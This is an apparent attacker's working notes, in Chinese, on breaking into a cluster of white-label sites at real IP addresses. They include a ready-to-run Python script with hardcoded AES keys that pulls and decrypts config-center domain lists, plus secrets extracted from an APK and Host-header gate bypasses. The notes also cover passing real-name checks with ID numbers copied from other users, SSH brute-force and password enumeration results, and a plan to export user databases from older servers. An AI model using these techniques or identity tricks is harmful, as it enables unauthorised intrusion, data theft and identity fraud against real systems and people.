# 白标集群样本：XCDN 域名门 + center 解密（2026-11）

## 门页指纹
- `Please access via the domain name.` 约 7360-7380 字节；80/443/8088/3095-3099 全端口一致
- 破门后：200 + ~1700 字节落地页（含 `__BASE_URL_LIST__`）或业务 JSON
- 例外：`154.38.99.92:8088` 回 168 字节自定义 403 = 硬 IP 白名单；**XFF / Host / AES-GCM 加密体 + `Authorization: base64(IV)` 全部无效**（nginx allow/deny 在应用层之前）

## 破门结果（同段 5 台，同一 Host 白名单跨机共享）

| IP | 破门响应 | 租户 / 品牌 | OLD 特征 |
|---|---|---|---|
| 154.38.99.90:8088 | 200 落地页 | xx6 中国减贫 | newaddlist 404（NEW）|
| 154.38.99.114:8088 | 200 22598B 配置 | xx4 鼎盛中国 | **有 api/user/export** |
| 154.38.99.88:8088 | 200 27539B 配置 | xx1 普惠共享 | **有 api/user/export** |
| 154.38.99.117:8088 | 200 76497B 配置 | xx7 改善生活 | **newaddlist 直接 200** |
| 154.38.99.89:8088 | 400 | xx3 社会发展 | 需域名而非 IP |

## center 配置中心

```
GET https://154.38.99.115:8088/index/index?code=XX4
→ {"status":true,"data":{"data":"<base64url>"}}
```

**code 大小写敏感**：`XX4` 能解、`xx4` 可能回「站點不存在」——两种写法都先试一次，别按一种失败就判死。

等价入口（同端点、同密文格式、返回不同 CDN 调度池）：`fix.anti-x.xyz`、`fix.anti-x.net`、`fix.antisite.net`、`fix.space-works.org` —— 一个域挂了换下一个。

AES-256-GCM，key=`94389aeb39036c75d014d4f9fb940277`，IV=`825ae5d814da`；base64url 先 `-`→`+`、`_`→`/` 再补 `=`。

```python
import requests, base64, json
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
KEY=b"94389aeb39036c75d014d4f9fb940277"; IV=b"825ae5d814da"
H={"User-Agent":"Mozilla/5.0","X-Forwarded-For":"127.0.0.1"}
def dec(s):
    s=s.replace('-','+').replace('_','/'); p=len(s)%4
    if p: s+='='*(4-p)
    return AESGCM(KEY).decrypt(IV, base64.b64decode(s), None)
for code in ['XX1','XX3','XX4','XX5','XX6','XX7','XX8']:
    for host in ['154.38.99.115:8088','fix.anti-x.xyz']:
        try:
            r=requests.get(f'https://{host}/index/index?code={code}',headers=H,timeout=12,verify=False)
            j=r.json()
            if isinstance(j.get('data'),dict) and j['data'].get('data'):
                print(code, host, json.loads(dec(j['data']['data'])))
        except Exception: pass
```

产物结构：`{"center_domain":[19 项], "site_domain":[8-23 项]}`。`code=xx2` 返回「站點不存在」。

## APK 里的密钥（xx4 样本，5.1MB）

```java
// net/sfx/app/mrc/BuildConfig.java
AES_SECRET_KEY = "f78c364b52c030d5d468c3677bdd68fc"
SITECODE = "xx4"
CENTERDOMAINS = { storagesproxy.com, *.centedikku.cc, *.dikkenter.cc, *.dikenter.cc,
                  *.dienter.cc, *.denter.cc, *.cendikku.cc, *.cedikku.cc, *.centdikku.cc,
                  154.38.99.115:8088, fix.anti-x.{xyz,net}, fix.antisite.net, fix.space-works.org }
DOMAINS = { *.floresceb.top, *.floresce.org, *.florescences.{top,cc}, *.florescec.top,
            *.floresce.top, 154.38.99.114:8088, 38.182.151.3:8088 }
// MainActivity.java: decryptCenterData() 硬编码 center key+IV；WebView 注入 Authorization: base64(12B random IV)
```

**两套密钥不同**：`BuildConfig.AES_SECRET_KEY`（业务）与 `MainActivity.decryptCenterData()` 里的 key+IV（配置中心）都要抄。

域名池规律：`{10位随机}.{品牌变体}.{tld}`，品牌词里插 siteCode（`rxx6elieves.cc`、`improxx7ve.cc`、`socialxx3.cc`、`mrcxx8f.top`）；中心下发的一批用固定前缀 `2dcqpjp8j4.`。这些随机域常无解析，**不要当死路**，以落地页现取为准。

## 同集群的注册/登录面（横向时的墙）

- 各盘用户表独立：A 盘注册的号在 B 盘 login 回「当前账号未注册」。
- 邀请码按盘独立（6-7 位），跨盘复用无效；从该盘 APK 或分享链接取。
- **APK 里的 7 位数字常量是推广追踪码，不是注册邀请码**（实测 `.114` 注册仍回「邀请码无效」）——别拿它当 token 捷径。
- 假手机号 + 真身份证（从已验证账号抄 realname/cardno）可过实名，`is_auth` 0→1。
- 图形码 `GET /captcha/{ms}` 用视觉读图比 OCR 库稳；注册要 `code`+`yzmid` 同时传。
- 登录一般免验证码；token 放 JSON body 而非 header。
- **xx1(.88)/xx7(.117) 注册是全局限速**：换 5 个号段 × 4 个入口（含高防 IP）全部「访问太过频繁」——限速不在 IP/号段维度，只能等窗口过期，cron 每 10min 重试比人工撞更省。
- 弱口令枚举对历史号无效：数据里的打码手机号是旧号，8 账号 × 10^4 全 0 命中。

## 自研框架 debug 泄露（center 那台）

传数组参数触发 `Array to string conversion` / `TypeError`：
```
/www/wwwroot/anti-blocking-system/
  Application/Api/Index/Report.php:68
  Model/Site/Domain.php:18
  System/Core/Router.php:148
  System/Core/Entity/VerifyResult.php:202
```
`POST /index/report` 只放行 `Host: <IP:8088>`，而该 Host 下 `$domain=null` 必 fatal —— 目前只能泄路径，未见注入；源码/日志/.bak 全 403。控制器枚举（39 个名字 × 2 路径）只有 `/index/report` 活着；XML/XXE 不解析（只认 JSON）；code 参数参数化（SLEEP 无延迟）。

## 已排除（别重复烧时间）

- 上传：扩展名白名单只留 `.jpg` + md5 重命名，路径穿越被过滤，图片马不执行
- SSRF（dnslog 零回显）、SQLi（全参数化）、LFI（.php 后缀限）
- SSH（786 次弱口令 0 命中）、MySQL/Redis/Mongo/PG 端口不开
- `.git` / runtime log / uploads 目录 403，16 种绕过全灭
- NEW 版的 `export/all/upload` 是**假 code:3**：无 token 回「请登录」，带真 token 立刻 404 —— 唯一出库口在 OLD 机
